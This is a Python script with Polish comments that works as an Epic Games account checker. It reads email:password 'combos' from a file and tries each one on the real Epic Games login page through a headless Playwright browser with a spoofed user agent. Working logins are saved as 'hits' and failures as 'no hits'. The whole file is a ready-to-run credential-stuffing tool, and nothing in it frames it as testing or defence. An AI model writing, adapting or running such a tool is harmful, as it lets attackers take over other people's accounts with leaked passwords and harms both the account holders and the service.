# main.py
import asyncio
from playwright.async_api import async_playwright
import os

async def check_account(email, password):
    """Sprawdza jedno konto przez przeglądarkę"""
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True)
        context = await browser.new_context(
            user_agent="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        )
        page = await context.new_page()

        try:
            # Przechodzimy na stronę logowania
            await page.goto("https://www.epicgames.com/idn/login/", wait_until="networkidle")
            
            # Wpisujemy dane
            await page.fill('input[name="username"]', email)
            await page.click('button[type="submit"]')
            await page.fill('input[name="password"]', password)
            await page.click('button[data-testid="login-button"]')
            
            # Czekamy na załadowanie strony po zalogowaniu
            await asyncio.sleep(5)
            
            # Sprawdzamy czy jesteśmy zalogowani
            current_url = page.url
            if "login" not in current_url.lower():
                return True  # Zalogowano sukcesem
            else:
                return False  # Logowanie nie powiodło się
                
        except Exception as e:
            print(f"[!] Błąd przy koncie {email}: {e}")
            return False
        finally:
            await browser.close()

def read_combos(filename):
    """Czyta combo.txt i zwraca listę kont"""
    if not os.path.exists(filename):
        return []
    with open(filename, 'r') as f:
        lines = f.readlines()
    combos = []
    for line in lines:
        line = line.strip()
        if ':' in line and line:
            parts = line.split(':', 1)
            if len(parts) == 2:
                combos.append((parts[0], parts[1]))
    return combos

def write_combo_file(filename, combos):
    """Zapisuje listę kont do pliku"""
    with open(filename, 'w') as f:
        for email, password in combos:
            f.write(f"{email}:{password}\n")

async def main():
    print("[*] Uruchamiam checker kont Epic Games...")
    
    # Czytamy combo.txt
    combos = read_combos("combo.txt")
    print(f"[+] Znaleziono {len(combos)} kont do sprawdzenia")
    
    hits = []
    nohits = []
    
    # Sprawdzamy każde konto
    for i, (email, password) in enumerate(combos):
        print(f"\n[{i+1}/{len(combos)}] Sprawdzam: {email}")
        
        result = await check_account(email, password)
        
        if result:
            hits.append((email, password))
            print(f"[+] HIT: {email} zadziałał!")
        else:
            nohits.append((email, password))
            print(f"[-] NO HIT: {email} nie zadziałał")
    
    # Zapisujemy wyniki
    print("\n[*] Zapisuję wyniki...")
    write_combo_file("hits.txt", hits)
    write_combo_file("nohits.txt", nohits)
    
    # Usuwamy sprawdzone konta z combo.txt
    write_combo_file("combo.txt", [])
    
    print(f"\n[+] Podsumowanie:")
    print(f"    Hits: {len(hits)}")
    print(f"    No Hits: {len(nohits)}")
    print(f"    Combo.txt został opróżniony")

if __name__ == "__main__":
    asyncio.run(main())
